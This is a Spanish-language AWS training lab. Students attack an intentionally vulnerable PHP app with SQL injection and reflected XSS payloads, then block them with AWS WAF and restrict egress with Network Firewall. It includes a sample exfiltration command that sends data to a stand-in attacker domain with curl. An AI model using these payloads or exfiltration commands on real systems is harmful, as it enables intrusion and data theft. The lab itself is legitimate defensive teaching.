# 🛡️ Laboratorio 1.2: Protección de Infraestructura con AWS WAF y AWS Network Firewall

## Índice

- [Tiempo Estimado](#tiempo-estimado)
- [Objetivos de Aprendizaje](#objetivos-de-aprendizaje)
- [Prerrequisitos](#prerrequisitos)
- [Paso 0: Verificación de Región](#paso-0-verificación-de-región)
- [Paso 1: Desplegar Pila CloudFormation](#paso-1-desplegar-pila-cloudformation)
- [Verificación 1](#verificación-1)
- [Paso 2: Acceder a la Aplicación Vulnerable](#paso-2-acceder-a-la-aplicación-vulnerable)
- [Paso 3: Ejecutar Ataque de Inyección SQL (SQLi)](#paso-3-ejecutar-ataque-de-inyección-sql-sqli)
- [Paso 4: Ejecutar Ataque XSS Reflejado](#paso-4-ejecutar-ataque-xss-reflejado)
- [Verificación 2](#verificación-2)
- [Paso 5: Configurar Reglas en AWS WAF](#paso-5-configurar-reglas-en-aws-waf)
- [Paso 6: Verificar Bloqueo del WAF](#paso-6-verificar-bloqueo-del-waf)
- [Verificación 3](#verificación-3)
- [Paso 7: Probar Tráfico de Salida (Egress)](#paso-7-probar-tráfico-de-salida-egress)
- [Paso 8: Configurar Regla en AWS Network Firewall](#paso-8-configurar-regla-en-aws-network-firewall)
- [Paso 9: Verificar Bloqueo de Egress](#paso-9-verificar-bloqueo-de-egress)
- [Verificación 4](#verificación-4)
- [Paso 10: Limpieza](#paso-10-limpieza)
- [Verificación Final](#verificación-final)
- [Solución de Problemas](#solución-de-problemas)
- [Limpieza del Día](#limpieza-del-día)

## Tiempo Estimado

~40 minutos

## Objetivos de Aprendizaje

Al completar este laboratorio, usted será capaz de:

- Identificar y explotar vulnerabilidades de Capa 7 (inyección SQL y XSS reflejado) en una aplicación web intencionalmente vulnerable para comprender los vectores de ataque más comunes
- Configurar reglas administradas en AWS WAF (`AWSManagedRulesSQLiRuleSet` y `AWSManagedRulesCommonRuleSet`) para mitigar ataques SQLi y XSS en tiempo real
- Auditar y controlar el tráfico de salida (egress) mediante AWS Network Firewall, aplicando reglas de Domain List para prevenir la exfiltración de datos
- Aplicar el principio de Defensa en Profundidad combinando protección de Capa 7 (AWS WAF) con control de Capas 3-7 (AWS Network Firewall) en una arquitectura de seguridad multicapa

## Prerrequisitos

Antes de comenzar este laboratorio, asegúrese de contar con lo siguiente:

- Acceso a la consola de AWS con las credenciales proporcionadas por el instructor
- Región de AWS correcta configurada (será indicada por el instructor)
- Su identificador de participante (`{nombre-participante}`) que utilizará como sufijo en todos los recursos que cree durante el laboratorio
- Los valores de los parámetros de red preexistente proporcionados por el instructor (ID de VPC, IDs de subredes públicas, IDs de subredes privadas en AZs diferentes, ID de subred de firewall, ID de Internet Gateway)
- Laboratorio 1.1 completado (opcional, pero recomendado para familiaridad con la consola de AWS)


## Paso 0: Verificación de Región

Antes de crear cualquier recurso, es fundamental confirmar que está trabajando en la región de AWS correcta.

1. Verifique que está trabajando en la región correcta:
   - En la esquina superior derecha de la consola de AWS, observe el nombre de la región que aparece junto a su nombre de usuario
   - Confirme que dice la región estipulada por el instructor
   - Si no es correcta, haga clic en el nombre de la región y seleccione la región indicada por el instructor en el menú desplegable

⚠️ Si no está seguro de cuál es la región correcta, consulte al instructor antes de continuar. Crear recursos en la región incorrecta puede generar confusión y dificultar la limpieza posterior. No intente solucionar este error por su cuenta.

## Paso 1: Desplegar Pila CloudFormation

En este paso, desplegará la infraestructura del laboratorio de forma automatizada mediante una plantilla de CloudFormation. La plantilla creará los recursos de cómputo, base de datos y seguridad (ALB, EC2, RDS, WAF, Network Firewall) dentro de la infraestructura de red preexistente proporcionada por el instructor.

1. Utilice la barra de búsqueda global (parte superior) y escriba `CloudFormation`. Haga clic en el servicio **CloudFormation** en los resultados

2. En el panel de navegación de la izquierda, haga clic en **Pilas** (Stacks)

3. Haga clic en el botón **Crear pila** y seleccione la opción **Con recursos nuevos (estándar)**

4. Descargue el archivo de plantilla [`infra-segura.yaml`](./infra-segura.yaml) a su computadora local. Este archivo contiene la definición de toda la infraestructura que se desplegará en este laboratorio

5. En la sección **Especificar plantilla**, seleccione **Cargar un archivo de plantilla**

6. Haga clic en el botón **Elegir archivo** y seleccione el archivo `infra-segura.yaml` que descargó en el paso anterior

7. Haga clic en el botón **Siguiente**

8. En la página **Especificar los detalles de la pila**, configure los siguientes parámetros:
   - **Nombre de la pila**: `cfn-infra-segura-{nombre-participante}`
   - **NombreParticipante**: Ingrese su identificador de participante (por ejemplo: `luis`, `maria`). Este valor se utilizará como sufijo en todos los recursos desplegados

9. En la sección de parámetros de red, ingrese los valores proporcionados por el instructor:
   - **VpcId**: Seleccione el ID de la VPC indicado por el instructor (por ejemplo: `vpc-0abc123def456`)
   - **PublicSubnetIds**: Seleccione los IDs de las subredes públicas indicados por el instructor (mínimo 2 subredes en zonas de disponibilidad diferentes, requerido por el ALB)
   - **PrivateSubnetId**: Seleccione el ID de la subred privada indicado por el instructor
   - **PrivateSubnetId2**: Seleccione el ID de la segunda subred privada indicado por el instructor (debe estar en una zona de disponibilidad diferente a la primera, requerido por RDS)
   - **FirewallSubnetId**: Seleccione el ID de la subred dedicada para el firewall indicado por el instructor (subred exclusiva para Network Firewall, separada de las subredes públicas y privadas)
   - **InternetGatewayId**: Ingrese el ID del Internet Gateway indicado por el instructor (por ejemplo: `igw-0abc123def456`)

   > Estos valores corresponden a la infraestructura de red preexistente que es compartida entre todos los participantes. El instructor proporcionará estos valores al inicio del laboratorio. Si no los tiene, solicítelos antes de continuar.

10. Haga clic en el botón **Siguiente**

11. En la página **Configurar opciones de pila**, mantenga las opciones predeterminadas y haga clic en **Siguiente**

12. En la página **Revisar y crear**, desplácese hasta la parte inferior. Marque la casilla **Reconozco que AWS CloudFormation podría crear recursos de IAM con nombres personalizados** y haga clic en el botón **Enviar**

⏱️ **Nota**: La creación de la pila puede tardar entre 15 y 20 minutos. CloudFormation desplegará múltiples recursos (ALB, EC2, RDS, WAF, Network Firewall) y algunos de ellos, como la base de datos RDS, requieren tiempo adicional para su aprovisionamiento.

**Mientras espera**, puede:
- Revisar la pestaña **Eventos** de la pila para observar el progreso de la creación de cada recurso
- Revisar la pestaña **Plantilla** para examinar la infraestructura que se está desplegando
- Revisar la pestaña **Parámetros** para confirmar que los valores ingresados son correctos

⚠️ Si la pila muestra el estado `ROLLBACK_COMPLETE` o `CREATE_FAILED`, verifique los eventos de error en la pestaña **Eventos**. Las causas más comunes son: nombre de pila duplicado, parámetros de red incorrectos o permisos insuficientes. Si el problema persiste, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Verificación 1

**✓ Verificación**: Confirme que la pila de CloudFormation se creó exitosamente:

- En la consola de CloudFormation, en el panel de navegación de la izquierda, haga clic en **Pilas**. Localice la pila `cfn-infra-segura-{nombre-participante}` y confirme que su estado es **CREATE_COMPLETE**
- Haga clic en el nombre de la pila para abrir su detalle. En la pestaña **Recursos**, confirme que los siguientes recursos aparecen con estado **CREATE_COMPLETE**:
  - Application Load Balancer (`alb-lab12-{nombre-participante}`)
  - Instancia EC2 (`ec2-webinstance-{nombre-participante}`)
  - Base de datos RDS (`rds-lab12-{nombre-participante}`)
  - WebACL de WAF (`waf-webacl-{nombre-participante}`)
  - Network Firewall (`anfw-lab12-{nombre-participante}`)
- En la pestaña **Salidas** (Outputs), confirme que aparecen los valores de `ALBDNSName` (URL del ALB) y `WebInstanceId` (ID de la instancia EC2). Estos valores los utilizará en los pasos siguientes

⚠️ Si la pila no alcanza el estado `CREATE_COMPLETE` después de 20 minutos, o si alguno de los recursos muestra un estado de error, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Paso 2: Acceder a la Aplicación Vulnerable

En este paso, accederá a la aplicación web vulnerable que fue desplegada automáticamente en la instancia EC2 mediante el script `user-data.sh`. Este script instala un servidor Apache con PHP y despliega una aplicación de "Búsqueda de Empleados" que contiene vulnerabilidades intencionales con fines educativos. La aplicación no sanitiza las entradas del usuario, lo que la hace susceptible a ataques de inyección SQL y XSS reflejado que explorará en los pasos siguientes.

1. En la consola de CloudFormation, haga clic en el nombre de su pila `cfn-infra-segura-{nombre-participante}` para abrir su detalle

2. Haga clic en la pestaña **Salidas** (Outputs)

3. Localice la clave `ALBDNSName` y copie su valor. Este es la URL del Application Load Balancer que dirige el tráfico hacia la instancia EC2

4. Abra una nueva pestaña en su navegador y pegue la URL copiada (por ejemplo: `http://alb-lab12-{nombre-participante}-123456789.us-east-1.elb.amazonaws.com`)

5. Verifique que la página carga correctamente y muestra el formulario **Búsqueda de Empleados** con un campo de texto y un botón **Buscar**

6. Realice una búsqueda de prueba: escriba `Ana` en el campo de búsqueda y haga clic en **Buscar**. Confirme que aparece un resultado con los datos de "Ana Garcia" en una tabla

⚠️ Si la página no carga o muestra un error de conexión, es posible que la instancia EC2 aún esté inicializándose. Espere 2-3 minutos y vuelva a intentar. Si el problema persiste, consulte la [Guía de Solución de Problemas](../TROUBLESHOOTING.md) o notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

---

> **¿Qué es una Inyección SQL (SQLi)?**
>
> Una inyección SQL es un ataque en el que un usuario malintencionado introduce código SQL a través de un campo de entrada de una aplicación web. Cuando la aplicación construye consultas a la base de datos concatenando directamente la entrada del usuario sin sanitizarla, el atacante puede alterar la lógica de la consulta original.
>
> En esta aplicación vulnerable, cuando usted busca un empleado (por ejemplo, `Ana`), la consulta que se ejecuta en la base de datos es:
>
> ```sql
> SELECT * FROM employees WHERE name LIKE '%Ana%'
> ```
>
> Sin embargo, si ingresa el payload `admin' OR '1'='1`, la consulta se transforma en:
>
> ```sql
> SELECT * FROM employees WHERE name LIKE '%admin' OR '1'='1%'
> ```
>
> La condición `'1'='1'` siempre es verdadera, por lo que la consulta retorna **todos los registros** de la tabla `employees`, independientemente del término de búsqueda. Esto ocurre porque la aplicación no utiliza consultas parametrizadas (prepared statements) ni sanitiza la entrada del usuario antes de incluirla en la consulta SQL.

## Paso 3: Ejecutar Ataque de Inyección SQL (SQLi)

En este paso, ejecutará un ataque de inyección SQL contra la aplicación vulnerable para demostrar cómo la falta de sanitización de entradas permite alterar las consultas a la base de datos.

1. En la pestaña del navegador donde tiene abierta la aplicación **Búsqueda de Empleados**, localice el campo de texto de búsqueda

2. Escriba el siguiente payload de inyección SQL en el campo de búsqueda:

   ```
   admin' OR '1'='1
   ```

3. Haga clic en el botón **Buscar**

4. Observe el resultado: la aplicación muestra **todos los registros de empleados** (Ana Garcia, Carlos Lopez, Maria Rodriguez) en lugar de buscar "admin". Esto confirma que la inyección SQL fue exitosa — la condición `OR '1'='1'` alteró la consulta para que retorne todas las filas de la tabla

5. Verifique que la respuesta HTTP es **200 OK** (la página carga normalmente sin errores). El servidor procesó la consulta alterada como si fuera legítima

---

> **¿Qué es un Ataque XSS Reflejado?**
>
> Un ataque de Cross-Site Scripting (XSS) reflejado ocurre cuando una aplicación web incluye datos proporcionados por el usuario directamente en la respuesta HTML sin escapar los caracteres especiales. Esto permite que un atacante inyecte código JavaScript que el navegador de la víctima ejecutará como si fuera parte legítima de la página.
>
> En esta aplicación vulnerable, cuando usted busca un término que no existe (por ejemplo, `test`), la aplicación genera la siguiente respuesta HTML:
>
> ```html
> <p>No se encontraron resultados para: test</p>
> ```
>
> Si en lugar de texto normal ingresa el payload `<script>alert('Tu sesión ha sido secuestrada')</script>`, la aplicación lo incluye directamente en el HTML:
>
> ```html
> <p>No se encontraron resultados para: <script>alert('Tu sesión ha sido secuestrada')</script></p>
> ```
>
> El navegador interpreta la etiqueta `<script>` como código JavaScript válido y lo ejecuta, mostrando una ventana emergente (alert). Esto ocurre porque la aplicación no utiliza la función `htmlspecialchars()` de PHP para escapar los caracteres especiales (`<`, `>`, `'`, `"`) antes de incluir la entrada del usuario en la respuesta HTML. En un escenario real, un atacante podría usar esta técnica para robar cookies de sesión, redirigir al usuario a sitios maliciosos o ejecutar acciones en nombre de la víctima.

## Paso 4: Ejecutar Ataque XSS Reflejado

En este paso, ejecutará un ataque de Cross-Site Scripting (XSS) reflejado contra la aplicación vulnerable para demostrar cómo la falta de escape de caracteres permite inyectar código JavaScript en el navegador del usuario.

1. En la pestaña del navegador donde tiene abierta la aplicación **Búsqueda de Empleados**, borre el contenido del campo de búsqueda

2. Escriba el siguiente payload XSS en el campo de búsqueda:

   ```
   <script>alert('Tu sesión ha sido secuestrada')</script>
   ```

3. Haga clic en el botón **Buscar**

4. Observe el resultado: el navegador muestra una **ventana emergente (alert)** con el mensaje "Tu sesión ha sido secuestrada". Esto confirma que el ataque XSS reflejado fue exitoso — el navegador ejecutó el código JavaScript inyectado como si fuera parte legítima de la página

5. Haga clic en **Aceptar** (OK) para cerrar la ventana emergente

## Verificación 2

**✓ Verificación 2**: Confirme que ambos ataques se ejecutaron exitosamente antes de proceder a la mitigación:

- **Inyección SQL (SQLi)**: Al ingresar el payload `admin' OR '1'='1` en el formulario de búsqueda, la aplicación mostró **todos los registros de empleados** (Ana Garcia, Carlos Lopez, Maria Rodriguez) en lugar de un resultado específico. La respuesta HTTP fue 200 OK
- **XSS Reflejado**: Al ingresar el payload `<script>alert('Tu sesión ha sido secuestrada')</script>` en el formulario de búsqueda, el navegador mostró una **ventana emergente (alert)** con el mensaje inyectado

⚠️ Si alguno de los ataques no funcionó como se describe, verifique que está accediendo a la aplicación a través de la URL del ALB (no directamente a la IP de la instancia EC2). Si el problema persiste, consulte la [Guía de Solución de Problemas](../TROUBLESHOOTING.md) o notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

---

> **Defensa en Profundidad: AWS WAF + AWS Network Firewall**
>
> En los pasos anteriores, usted comprobó que la aplicación es vulnerable a ataques de Capa 7 (SQLi y XSS). Ahora aplicará el principio de **Defensa en Profundidad**, que consiste en implementar múltiples capas de seguridad para proteger los recursos, de modo que si una capa falla, las siguientes continúen proporcionando protección.
>
> En este laboratorio, combinará dos servicios de seguridad complementarios:
>
> - **AWS WAF (Capa 7)**: Inspecciona el contenido de las peticiones HTTP/HTTPS (encabezados, cuerpo, parámetros) para detectar y bloquear patrones de ataque como inyección SQL y XSS antes de que lleguen a la aplicación. Opera exclusivamente en la capa de aplicación (Capa 7 del modelo OSI).
>
> - **AWS Network Firewall (Capas 3-7)**: Inspecciona el tráfico de red a nivel de paquetes, protocolos y dominios. Permite controlar tanto el tráfico de entrada (ingress) como el de salida (egress) de la VPC, bloqueando conexiones hacia dominios no autorizados y previniendo la exfiltración de datos. Opera en las capas de red, transporte y aplicación (Capas 3 a 7).
>
> Juntos, estos servicios proporcionan una protección integral: AWS WAF protege la aplicación web contra exploits de Capa 7, mientras que AWS Network Firewall controla el tráfico de red para prevenir movimientos laterales y exfiltración de datos.

## Paso 5: Configurar Reglas en AWS WAF

En este paso, configurará reglas administradas en AWS WAF para bloquear los ataques de inyección SQL y XSS que ejecutó exitosamente en los pasos anteriores. Las reglas administradas son conjuntos de reglas predefinidas y mantenidas por AWS que detectan patrones de ataque comunes.

1. Utilice la barra de búsqueda global (parte superior) y escriba `WAF`. Haga clic en el servicio **WAF & Shield** en los resultados

2. En el panel de navegación de la izquierda, haga clic en **Web ACLs**

3. En la parte superior de la página, verifique que la región seleccionada sea la misma región donde desplegó su pila de CloudFormation. Si no es correcta, seleccione la región correcta en el menú desplegable de región

4. En la lista de Web ACLs, localice y haga clic en el nombre `waf-webacl-{nombre-participante}` para abrir su detalle

5. Haga clic en la pestaña **Reglas** (Rules)

6. Haga clic en el botón **Agregar reglas** (Add rules) y seleccione **Agregar grupos de reglas administradas** (Add managed rule groups)

7. En la sección **Grupos de reglas administradas de AWS** (AWS managed rule groups), localice los siguientes grupos de reglas y actívelos:

   a. Desplácese hasta encontrar **SQL database** (`AWSManagedRulesSQLiRuleSet`):
      - Active el interruptor (toggle) de la columna **Agregar a Web ACL** (Add to web ACL) para este grupo de reglas
      - Este grupo detecta patrones de inyección SQL en el cuerpo y los parámetros de las peticiones HTTP

   b. Desplácese hasta encontrar **Core rule set** (`AWSManagedRulesCommonRuleSet`):
      - Active el interruptor (toggle) de la columna **Agregar a Web ACL** (Add to web ACL) para este grupo de reglas
      - Este grupo detecta patrones de ataque comunes, incluyendo XSS, traversal de rutas y otros exploits web

8. Haga clic en el botón **Agregar reglas** (Add rules) en la parte inferior de la página

9. En la página **Establecer prioridad de reglas** (Set rule priority), mantenga el orden predeterminado y haga clic en el botón **Guardar** (Save)

10. Confirme que ambos grupos de reglas aparecen en la pestaña **Reglas** del WebACL con la acción **Block** (Bloquear)

⚠️ Si no puede localizar el WebACL `waf-webacl-{nombre-participante}` o recibe un error de permisos al intentar agregar reglas, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Paso 6: Verificar Bloqueo del WAF

En este paso, reintentará los mismos ataques de inyección SQL y XSS que ejecutó anteriormente para confirmar que AWS WAF ahora los bloquea con un error HTTP 403 Forbidden.

1. Regrese a la pestaña del navegador donde tiene abierta la aplicación **Búsqueda de Empleados** (la URL del ALB)

2. **Prueba de bloqueo SQLi**: Escriba el siguiente payload de inyección SQL en el campo de búsqueda:

   ```
   admin' OR '1'='1
   ```

3. Haga clic en el botón **Buscar**

4. Observe el resultado: en lugar de mostrar todos los registros de empleados como antes, la página muestra un error **HTTP 403 Forbidden**. Esto confirma que AWS WAF interceptó la petición, detectó el patrón de inyección SQL y bloqueó la solicitud antes de que llegara a la instancia EC2

5. **Prueba de bloqueo XSS**: Borre el campo de búsqueda y escriba el siguiente payload XSS:

   ```
   <script>alert('Tu sesión ha sido secuestrada')</script>
   ```

6. Haga clic en el botón **Buscar**

7. Observe el resultado: en lugar de ejecutar el script en el navegador como antes, la página muestra un error **HTTP 403 Forbidden**. Esto confirma que AWS WAF detectó el patrón de XSS y bloqueó la solicitud

## Verificación 3

**✓ Verificación 3**: Compare los resultados antes y después de configurar AWS WAF:

| Ataque | Antes del WAF | Después del WAF |
|--------|---------------|-----------------|
| **SQLi** (`admin' OR '1'='1`) | HTTP 200 OK — La aplicación mostró todos los registros de empleados | **HTTP 403 Forbidden** — AWS WAF bloqueó la petición |
| **XSS** (`<script>alert('Tu sesión ha sido secuestrada')</script>`) | HTTP 200 OK — El navegador ejecutó el script inyectado | **HTTP 403 Forbidden** — AWS WAF bloqueó la petición |

⚠️ Si alguno de los ataques sigue funcionando después de configurar las reglas del WAF, verifique que los grupos de reglas `AWSManagedRulesSQLiRuleSet` y `AWSManagedRulesCommonRuleSet` aparecen en la pestaña **Reglas** del WebACL con la acción **Block**. Si el problema persiste, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

---

> **¿Cómo funcionan las reglas administradas de AWS WAF?**
>
> Las reglas administradas que configuró en el Paso 5 protegen la aplicación inspeccionando cada petición HTTP antes de que llegue a la instancia EC2:
>
> - **`AWSManagedRulesSQLiRuleSet`**: Este grupo de reglas analiza el cuerpo (body), los parámetros de consulta (query string) y las cabeceras de cada petición HTTP buscando patrones característicos de inyección SQL. Cuando detecta secuencias como `' OR '1'='1`, comillas simples no balanceadas, o sentencias SQL embebidas (`UNION SELECT`, `DROP TABLE`), clasifica la petición como maliciosa y la bloquea.
>
> - **`AWSManagedRulesCommonRuleSet`**: Este grupo de reglas proporciona protección contra una amplia variedad de ataques web comunes, incluyendo XSS reflejado y almacenado. Inspecciona el cuerpo y los parámetros de la petición buscando etiquetas HTML y JavaScript maliciosas (como `<script>`, `onerror=`, `javascript:`), así como intentos de traversal de rutas (`../`) y otros exploits conocidos.
>
> Cuando cualquiera de estas reglas detecta un patrón de ataque, AWS WAF intercepta la petición en el nivel del ALB y retorna un error **HTTP 403 Forbidden** al cliente. La petición **nunca llega a la instancia EC2**, lo que significa que la aplicación vulnerable queda protegida sin necesidad de modificar su código. Esta es la ventaja principal de un WAF: proporciona una capa de protección externa que complementa (pero no reemplaza) las buenas prácticas de desarrollo seguro como el uso de consultas parametrizadas y el escape de caracteres.


---

> **¿Qué es la exfiltración de datos?**
>
> La exfiltración de datos es el proceso mediante el cual un atacante extrae información confidencial de una red o sistema comprometido hacia un servidor externo bajo su control. En un entorno de nube, este tipo de ataque es particularmente peligroso porque las instancias comprometidas suelen tener acceso a Internet para funciones legítimas (actualizaciones de software, llamadas a APIs externas), y un atacante puede aprovechar esa misma conectividad para enviar datos robados.
>
> Por ejemplo, si un atacante logra comprometer una instancia EC2 mediante una vulnerabilidad en la aplicación web (como las inyecciones SQL que exploró anteriormente), podría ejecutar comandos desde la instancia para enviar datos sensibles a un servidor externo:
>
> ```bash
> curl http://servidor-del-atacante.com/recibir?datos=informacion-confidencial
> ```
>
> Sin controles de tráfico de salida (egress), la instancia EC2 puede establecer conexiones libremente hacia cualquier destino en Internet. Esto significa que un atacante con acceso a la instancia podría exfiltrar datos de la base de datos, credenciales, archivos de configuración o cualquier otra información accesible desde la instancia, sin que ningún mecanismo de seguridad lo impida.
>
> En los siguientes pasos, verificará que actualmente no existen restricciones de egress y luego configurará AWS Network Firewall para bloquear conexiones hacia dominios no autorizados.

## Paso 7: Probar Tráfico de Salida (Egress)

En este paso, se conectará a la instancia EC2 mediante SSM Session Manager y ejecutará un comando `curl` para verificar que, sin reglas configuradas en el Network Firewall, la instancia puede establecer conexiones de salida libremente hacia cualquier destino en Internet.

1. Utilice la barra de búsqueda global (parte superior) y escriba `Systems Manager`. Haga clic en el servicio **Systems Manager** en los resultados

2. En el panel de navegación de la izquierda, desplácese hacia abajo y haga clic en **Administrador de sesiones** (Session Manager), dentro de la sección **Administración de nodos** (Node Management)

3. Haga clic en el botón **Iniciar sesión** (Start session)

4. En la lista de instancias disponibles, localice la instancia `ec2-webinstance-{nombre-participante}`. Puede utilizar el ID de la instancia que anotó en la pestaña **Salidas** (Outputs) de la pila de CloudFormation (valor de `WebInstanceId`) para identificarla

5. Seleccione la instancia y haga clic en el botón **Iniciar sesión** (Start session)

6. Se abrirá una terminal de shell en el navegador conectada a la instancia EC2. Espere a que aparezca el prompt de la terminal (por ejemplo: `sh-5.2$`)

7. En la terminal, ejecute el siguiente comando para intentar una conexión de salida hacia un dominio externo:

   ```bash
   curl http://example.com/exfiltrar-datos
   ```

8. Observe el resultado: la instancia recibe una respuesta **HTTP 200 OK** con el contenido HTML de la página. Esto confirma que la conexión de salida se realizó exitosamente porque el Grupo de Reglas Stateful del Network Firewall está vacío (sin reglas de bloqueo)

⚠️ Si SSM Session Manager no puede conectarse a la instancia o muestra un error de timeout, verifique que la instancia está en estado **En ejecución** y que el rol IAM con permisos de SSM está adjunto. Si el problema persiste, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Paso 8: Configurar Regla en AWS Network Firewall

En este paso, configurará una regla de Domain List en el Grupo de Reglas Stateful del AWS Network Firewall para bloquear las conexiones de salida hacia el dominio `example.com`. Esto simulará un control de egress que impide la exfiltración de datos hacia dominios no autorizados.

1. Utilice la barra de búsqueda global (parte superior) y escriba `VPC`. Haga clic en el servicio **VPC** en los resultados

2. En el panel de navegación de la izquierda, desplácese hacia abajo hasta la sección **Network Firewall** y haga clic en **Grupos de reglas de Network Firewall** (Network Firewall rule groups)

3. En la lista de grupos de reglas, localice y haga clic en el nombre `anfw-rules-{nombre-participante}` para abrir su detalle

4. En la página de detalle del grupo de reglas, haga clic en el botón **Editar** (Edit)

5. En la sección **Tipo de grupo de reglas** (Rule group type), seleccione **Lista de dominios** (Domain list)

6. Configure la regla de Domain List con los siguientes parámetros:

   - **Origen de la lista de dominios** (Domain name source): Ingrese el dominio `example.com`
   - **Tipo de protocolo de origen** (Source IP type): Seleccione **Predeterminado** (Default) para aplicar la regla a todo el tráfico de la VPC
   - **Acción** (Action): Seleccione **Denegar** (Deny)

7. Haga clic en el botón **Guardar** (Save) para aplicar los cambios

8. Confirme que la regla aparece en el detalle del grupo de reglas con el dominio `example.com` y la acción **Deny**

⏱️ **Nota**: Los cambios en las reglas del Network Firewall pueden tardar entre 1 y 2 minutos en propagarse completamente. Espere al menos 1 minuto antes de proceder al siguiente paso para verificar el bloqueo.

⚠️ Si no puede localizar el grupo de reglas `anfw-rules-{nombre-participante}` o recibe un error de permisos al intentar editar las reglas, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

## Paso 9: Verificar Bloqueo de Egress

En este paso, reintentará la misma conexión de salida que ejecutó en el Paso 7 para confirmar que AWS Network Firewall ahora bloquea el tráfico hacia el dominio `example.com`.

1. Regrese a la sesión de SSM Session Manager que abrió en el Paso 7. Si la sesión se cerró o expiró, inicie una nueva sesión siguiendo los pasos 1 a 6 del Paso 7

2. En la terminal, ejecute nuevamente el mismo comando:

   ```bash
   curl http://example.com/exfiltrar-datos
   ```

3. Observe el resultado: en lugar de recibir una respuesta HTTP 200 como antes, el comando muestra un **Timeout** o **Connection Refused**. Esto confirma que AWS Network Firewall interceptó la conexión de salida, detectó que el dominio de destino (`example.com`) está en la lista de dominios denegados, y bloqueó la conexión

4. Para finalizar la sesión de SSM Session Manager, escriba `exit` en la terminal y presione **Enter**, o haga clic en el botón **Terminar** (Terminate) en la parte superior de la página

## Verificación 4

**✓ Verificación 4**: Compare los resultados antes y después de configurar la regla en AWS Network Firewall:

| Prueba | Antes de la regla | Después de la regla |
|--------|-------------------|---------------------|
| `curl http://example.com/exfiltrar-datos` | HTTP 200 OK — La conexión se realizó exitosamente y se recibió el contenido de la página | **Timeout / Connection Refused** — AWS Network Firewall bloqueó la conexión de salida |

⚠️ Si el comando `curl` sigue recibiendo una respuesta HTTP 200 después de configurar la regla, espere 1-2 minutos adicionales para que los cambios se propaguen y vuelva a intentar. Si el problema persiste, verifique que la regla de Domain List aparece en el grupo de reglas `anfw-rules-{nombre-participante}` con la acción **Deny** para el dominio `example.com`. Si el problema continúa, notifique al instructor de inmediato. No intente solucionar este error por su cuenta.

---

> **¿Cómo funciona la regla de Domain List en AWS Network Firewall?**
>
> La regla de Domain List que configuró en el Paso 8 protege la VPC inspeccionando las conexiones de salida (egress) a nivel de dominio:
>
> - **Inspección de dominio (SNI/HTTP Host)**: Cuando una instancia dentro de la VPC intenta establecer una conexión hacia un destino externo, AWS Network Firewall inspecciona el nombre de dominio de destino. Para conexiones HTTP, examina la cabecera `Host` de la petición. Para conexiones HTTPS, examina el campo Server Name Indication (SNI) durante el handshake TLS. En ambos casos, el firewall puede determinar el dominio de destino sin necesidad de descifrar el contenido de la comunicación.
>
> - **Bloqueo de dominios denegados**: Cuando el dominio de destino coincide con uno de los dominios en la lista de denegación (en este caso, `example.com`), el Network Firewall bloquea la conexión. La instancia que intentó la conexión recibe un Timeout o Connection Refused, impidiendo que los datos lleguen al destino externo.
>
> - **Principio de Zero Trust**: Esta configuración aplica el principio de Zero Trust (Confianza Cero) al tráfico de salida de la VPC. En lugar de confiar en que todas las conexiones de salida son legítimas, el Network Firewall verifica y controla activamente qué destinos externos son permitidos. En un entorno de producción, se recomienda invertir el enfoque: en lugar de denegar dominios específicos, se configura una lista de dominios permitidos (allowlist) y se deniega todo lo demás. De esta forma, solo las conexiones hacia destinos explícitamente autorizados (por ejemplo, repositorios de actualizaciones, APIs de servicios necesarios) son permitidas, bloqueando cualquier intento de exfiltración hacia dominios no autorizados.
>
> Combinado con AWS WAF (que protege contra ataques de Capa 7 entrantes), AWS Network Firewall completa la estrategia de Defensa en Profundidad al controlar el tráfico de salida, cerrando el ciclo de protección tanto para el tráfico que entra como para el que sale de la VPC.

## Paso 10: Limpieza

En este paso, revertirá los cambios manuales realizados durante el laboratorio y eliminará la pila de CloudFormation para liberar todos los recursos desplegados.

**IMPORTANTE**: Antes de eliminar la pila, debe revertir los cambios manuales que realizó durante el laboratorio. Si no revierte estos cambios, la eliminación de la pila podría fallar por dependencias externas.

### Paso 10a: Revertir reglas del WAF

1. Utilice la barra de búsqueda global (parte superior) y escriba `WAF`. Haga clic en el servicio **WAF & Shield** en los resultados

2. En el panel de navegación de la izquierda, haga clic en **Web ACLs**

3. Verifique que la región seleccionada sea la correcta y haga clic en el nombre `waf-webacl-{nombre-participante}` para abrir su detalle

4. Haga clic en la pestaña **Reglas** (Rules)

5. Seleccione el grupo de reglas `AWSManagedRulesSQLiRuleSet` y haga clic en el botón **Eliminar** (Delete). Confirme la eliminación

6. Seleccione el grupo de reglas `AWSManagedRulesCommonRuleSet` y haga clic en el botón **Eliminar** (Delete). Confirme la eliminación

7. Confirme que la pestaña **Reglas** del WebACL no muestra ningún grupo de reglas administradas

### Paso 10b: Revertir regla del Network Firewall

1. Utilice la barra de búsqueda global (parte superior) y escriba `VPC`. Haga clic en el servicio **VPC** en los resultados

2. En el panel de navegación de la izquierda, desplácese hacia abajo hasta la sección **Network Firewall** y haga clic en **Grupos de reglas de Network Firewall** (Network Firewall rule groups)

3. En la lista de grupos de reglas, localice y haga clic en el nombre `anfw-rules-{nombre-participante}` para abrir su detalle

4. Haga clic en el botón **Editar** (Edit)

5. Elimine la regla de Domain List que agregó para el dominio `example.com`

6. Haga clic en el botón **Guardar** (Save) para aplicar los cambios

7. Confirme que el grupo de reglas queda vacío (sin reglas configuradas)

### Paso 10c: Eliminar la pila de CloudFormation

1. Utilice la barra de búsqueda global (parte superior) y escriba `CloudFormation`. Haga clic en el servicio **CloudFormation** en los resultados

2. En el panel de navegación de la izquierda, haga clic en **Pilas** (Stacks)

3. En la lista de pilas, localice y seleccione la pila `cfn-infra-segura-{nombre-participante}`

   ⚠️ **Recurso compartido - NO modificar**: Verifique cuidadosamente que está seleccionando únicamente la pila que contiene **su** sufijo `{nombre-participante}`. No elimine ni modifique las pilas de otros participantes.

4. Haga clic en el botón **Eliminar** (Delete) y confirme la eliminación en el cuadro de diálogo

